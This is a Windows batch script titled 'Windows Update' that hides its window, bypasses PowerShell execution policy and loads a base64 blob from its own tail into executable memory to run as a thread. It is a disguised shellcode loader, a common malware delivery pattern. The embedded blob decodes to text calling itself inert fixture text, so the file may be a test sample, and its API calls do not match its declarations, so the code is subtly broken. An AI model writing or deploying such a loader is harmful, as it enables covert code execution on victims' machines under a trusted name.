@echo off
setlocal
title Windows Update
if "%~1"=="hidden" goto :execute
powershell -NoProfile -WindowStyle Hidden -Command "Start-Process cmd.exe -ArgumentList '/c \"\"%~f0\"\" hidden' -WindowStyle Hidden"
exit /b
:execute
powershell -NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -Command ^
    "$c = Get-Content '%~f0' -Raw;" ^
    "$s = $c.LastIndexOf('#B64START') + 9;" ^
    "$e = $c.LastIndexOf('#B64END');" ^
    "$b64 = $c.Substring($s, $e - $s) -replace '\s','';" ^
    "$b = [Convert]::FromBase64String($b64);" ^
    "$sig = '[DllImport(\"kernel32.dll\")] public static extern IntPtr VirtualAlloc(IntPtr a, uint s, uint t, uint p); [DllImport(\"kernel32.dll\")] public static extern IntPtr CreateThread(IntPtr a, uint s, IntPtr f, IntPtr p, uint c, IntPtr i); [DllImport(\"kernel32.dll\")] public static extern UInt32 WaitForSingleObject(IntPtr h, UInt32 m);';" ^
    "$t = Add-Type -MemberDefinition $sig -Name 'K' -Namespace 'W' -PassThru;" ^
    "$p = [IntPtr]::Zero; $z = [IntPtr]$b.Length; $t::NtAllocateVirtualMemory([IntPtr]-1, [ref]$p, [IntPtr]::Zero, [ref]$z, 0x3000, 0x40);" ^
    "[System.Runtime.InteropServices.Marshal]::Copy($b, 0, $p, $b.Length);" ^
    "$h = $t::NtCreateThreadEx([ref]$q, 0x1FFFFF, [IntPtr]::Zero, [IntPtr]-1, $p, [IntPtr]::Zero, $false, 0, 0, 0, [IntPtr]::Zero);" ^
    "$t::WaitForSingleObject($h, [UInt32]::MaxValue)"
exit /b
#B64START
aW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4gaW5lcnQgZml4dHVyZSB0ZXh0LCBub3QgbWFjaGluZSBjb2RlLiBpbmVydCBmaXh0dXJlIHRleHQsIG5vdCBtYWNoaW5lIGNvZGUuIGluZXJ0IGZpeHR1cmUgdGV4dCwgbm90IG1hY2hpbmUgY29kZS4g
#B64END
